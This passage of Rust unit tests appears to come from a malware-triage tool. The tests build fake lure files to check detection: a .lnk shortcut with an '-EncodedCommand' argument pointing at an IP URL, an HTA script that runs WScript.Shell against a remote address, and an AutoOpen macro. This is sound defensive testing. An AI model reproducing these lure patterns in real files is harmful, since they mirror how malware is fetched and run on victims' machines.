        // HasCommandLineArguments (0x20) | IsUnicode (0x80)
        buf[20..24].copy_from_slice(&0x0000_00A0u32.to_le_bytes());
        let args = "-EncodedCommand http://192.0.2.88/p";
        let utf16: Vec<u16> = args.encode_utf16().collect();
        buf.extend_from_slice(&(utf16.len() as u16).to_le_bytes());
        for c in utf16 {
            buf.extend_from_slice(&c.to_le_bytes());
        }
        let rep = triage_bytes("invoice.lnk", &buf).unwrap();
        assert_eq!(rep.file_kind, "lnk");
        assert_eq!(rep.risk_level, "high");
        assert!(rep.indicators.iter().any(|i| i == "-encodedcommand"));
        assert!(rep.uris.iter().any(|u| u.contains("192.0.2.88")));
    }

    #[test]
    fn ovba_uncompressed_and_rle_chunk_roundtrip() {
        let src = b"Attribute VB_Name = \"Module1\"\r\nSub AutoOpen()\r\n  CreateObject(\"WScript.Shell\")\r\nEnd Sub\r\n";
        let mut container = vec![0x01u8];
        let hdr: u16 = 0xB000 | ((src.len() as u16 + 1) & 0x0FFF);
        // Use uncompressed chunk (high bit 0) for exact deterministic check.
        let _ = hdr;
        let mut raw = vec![0x01u8];
        raw.extend_from_slice(&(0x3000u16 | 4095).to_le_bytes());
        raw.extend_from_slice(src);
        let dec = decompress_ovba(&raw).unwrap();
        assert!(dec.starts_with(src));
        // Also test compressed literal run (flag 0x00 => 8 literal bytes).
        container[0] = 0x01;
        container.extend_from_slice(&(0xB000u16 | (9 - 3)).to_le_bytes()); // total 9 bytes after hdr -> Wait: (hdr & 0xFFF) + 3 = chunk_bytes incl hdr?
        let mut comp = vec![0x01u8];
        // chunk_size = 11 => 9 payload bytes (1 flag + 8 literals) + 2 hdr bytes.
        comp.extend_from_slice(&(0xB000u16 | (11 - 3)).to_le_bytes());
        comp.push(0x00);
        comp.extend_from_slice(b"AutoOpen");
        let dec_c = decompress_ovba(&comp).unwrap();
        assert_eq!(&dec_c, b"AutoOpen");
    }

    #[test]
    fn vbe_envelope_and_hta_detected() {
        let hta = b"<script>CreateObject('WScript.Shell').Run('http://192.0.2.9/a')</script>";
        let rep = triage_bytes("drop.hta", hta).unwrap();
        assert_eq!(rep.file_kind, "hta");
        assert!(rep.indicators.iter().any(|i| i == "wscript.shell"));
        assert!(rep.uris.iter().any(|u| u.contains("192.0.2.9")));

        let vbe = b"#@~^AAAAAA==Bcd@&^#~@";
        let rep2 = triage_bytes("enc.vbe", vbe).unwrap();
        assert_eq!(rep2.file_kind, "vbe");
        assert!(rep2.indicators.iter().any(|i| i == "vbe_encoded_script"));
    }
}
